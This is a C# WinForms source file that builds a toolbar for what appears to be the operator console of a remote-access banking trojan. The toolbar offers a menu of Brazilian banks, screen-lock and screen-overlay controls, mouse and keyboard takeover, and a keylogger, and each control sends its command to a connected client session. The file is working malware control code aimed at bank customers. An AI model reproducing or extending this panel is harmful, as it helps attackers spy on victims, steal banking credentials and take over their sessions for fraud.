#nullable disable
using System;
using System.Drawing;
using System.Windows.Forms;
using ExemploGrpc;

namespace ServidorScreenPanel
{
    /// <summary>
    /// Toolbar compacta com controles essenciais
    /// </summary>
    public class BankToolbar : Panel
    {
        private readonly ClientSession _session;
        private readonly ScreenViewerForm _screenViewerForm;

        private ComboBox _cmbBancos;
        private Button _btnPais;
        private Button _btnTrava;
        private Button _btnFerramentas;
        private Button _btnLog;
        private Button _btnPrint;
        private Button _btnFrente;
        private Button _btnFuncao;
        private Button _btnEncerrar;

        private ContextMenuStrip _menuPaises;
        private ContextMenuStrip _menuFerramentas;

        private bool _travado = false;

        public BankToolbar(ClientSession session, ScreenViewerForm screenViewerForm)
        {
            _session = session;
            _screenViewerForm = screenViewerForm;
            InitializeToolbar();
        }

        private void InitializeToolbar()
        {
            this.BackColor = Color.FromArgb(45, 45, 48);
            this.Height = 45;
            this.Dock = DockStyle.Top;

            int x = 5;
            const int height = 35;
            const int spacing = 5;

            // Combobox Bancos
            _cmbBancos = new ComboBox
            {
                Location = new Point(x, 5),
                Width = 150,
                Height = height,
                DropDownStyle = ComboBoxStyle.DropDownList,
                BackColor = Color.FromArgb(60, 60, 60),
                ForeColor = Color.White,
                Font = new Font("Arial", 9)
            };
            _cmbBancos.Items.AddRange(new[] { "B9D", "BRASIL TRUCK", "BRADESCO", "CAIXA", "ITAU" });
            this.Controls.Add(_cmbBancos);
            x += 160;

            // País
            _btnPais = CreateButton("PAÍS", x, height, 70);
            _btnPais.Click += (s, e) => ShowPaisMenu();
            this.Controls.Add(_btnPais);
            x += 75 + spacing;

            // Trava/Destrava
            _btnTrava = CreateButton("🔓 Destravado", x, height, 120);
            _btnTrava.BackColor = Color.Green;
            _btnTrava.ForeColor = Color.White;
            _btnTrava.Click += (s, e) => ToggleTrava();
            this.Controls.Add(_btnTrava);
            x += 125 + spacing;

            // Ferramentas
            _btnFerramentas = CreateButton("FERRAMENTAS", x, height, 110);
            _btnFerramentas.Click += (s, e) => ShowFerramentasMenu();
            this.Controls.Add(_btnFerramentas);
            x += 115 + spacing;

            // LOG
            _btnLog = CreateButton("LOG", x, height, 55);
            _btnLog.Click += (s, e) => ExecuteCommand("LOG");
            this.Controls.Add(_btnLog);
            x += 60 + spacing;

            // Print
            _btnPrint = CreateButton("Print", x, height, 55);
            _btnPrint.Click += (s, e) => ExecuteCommand("PRINT");
            this.Controls.Add(_btnPrint);
            x += 60 + spacing;

            // 👁️ Frente
            _btnFrente = CreateButton("👁️Frente", x, height, 80);
            _btnFrente.Click += (s, e) => ExecuteCommand("SCREEN_FRONT");
            this.Controls.Add(_btnFrente);
            x += 85 + spacing;

            // 🖥️ Função
            _btnFuncao = CreateButton("🖥️Função", x, height, 80);
            _btnFuncao.Click += (s, e) => ExecuteCommand("SCREEN_FUNCTION");
            this.Controls.Add(_btnFuncao);
            x += 85 + spacing;

            // Extension
            var btnExtension = CreateButton("Extension", x, height, 85);
            btnExtension.Click += (s, e) => ExecuteCommand("EXTENSION");
            this.Controls.Add(btnExtension);
            x += 90 + spacing;

            // Encerrar (vermelho)
            _btnEncerrar = CreateButton("ENCERRAR", x, height, 90);
            _btnEncerrar.BackColor = Color.FromArgb(200, 30, 30);
            _btnEncerrar.ForeColor = Color.White;
            _btnEncerrar.Click += (s, e) => _screenViewerForm?.Close();
            this.Controls.Add(_btnEncerrar);

            InitializeMenus();
        }

        private Button CreateButton(string text, int x, int height, int width)
        {
            return new Button
            {
                Text = text,
                Location = new Point(x, 5),
                Width = width,
                Height = height,
                BackColor = Color.FromArgb(60, 60, 60),
                ForeColor = Color.White,
                Font = new Font("Arial", 9, FontStyle.Bold),
                FlatStyle = FlatStyle.Flat
            };
        }

        private void InitializeMenus()
        {
            // Menu Países
            _menuPaises = new ContextMenuStrip
            {
                BackColor = Color.FromArgb(45, 45, 48),
                ForeColor = Color.White
            };

            foreach (var pais in new[] { "BRASIL", "PORTUGAL", "ESPANHA", "MEXICO", "ARGENTINA" })
            {
                var item = new ToolStripMenuItem { Text = pais, ForeColor = Color.White };
                item.Click += (s, e) => ExecuteCommand($"PAIS_{pais}");
                _menuPaises.Items.Add(item);
            }

            // Menu Ferramentas
            _menuFerramentas = new ContextMenuStrip
            {
                BackColor = Color.FromArgb(45, 45, 48),
                ForeColor = Color.White
            };

            var ferramentas = new[] 
            { 
                "👁️ Cursor", 
                "⌨️ Teclado", 
                "🖱️ Mouse", 
                "🔤 Keylogger", 
                "🔐 Bloqueios", 
                "⚙️ Sistema" 
            };

            foreach (var ferramenta in ferramentas)
            {
                var item = new ToolStripMenuItem { Text = ferramenta, ForeColor = Color.White };
                item.Click += (s, e) => ExecuteCommand($"TOOL_{ferramenta.Replace(" ", "_")}");
                _menuFerramentas.Items.Add(item);
            }
        }

        private void ShowPaisMenu()
        {
            _menuPaises?.Show(MousePosition);
        }

        private void ShowFerramentasMenu()
        {
            _menuFerramentas?.Show(MousePosition);
        }

        private void ToggleTrava()
        {
            _travado = !_travado;
            if (_travado)
            {
                _btnTrava.Text = "🔒 Travado";
                _btnTrava.BackColor = Color.FromArgb(200, 30, 30);
            }
            else
            {
                _btnTrava.Text = "🔓 Destravado";
                _btnTrava.BackColor = Color.Green;
            }
            ExecuteCommand(_travado ? "LOCK_ON" : "LOCK_OFF");
        }

        private void ExecuteCommand(string command)
        {
            try
            {
                if (_session != null)
                {
                    var cmd = new ScreenCommand { Type = command };
                    _session.SendCommandAsync(cmd).Wait();
                }
            }
            catch (Exception ex)
            {
                MessageBox.Show($"Erro ao executar comando: {ex.Message}");
            }
        }
    }
}
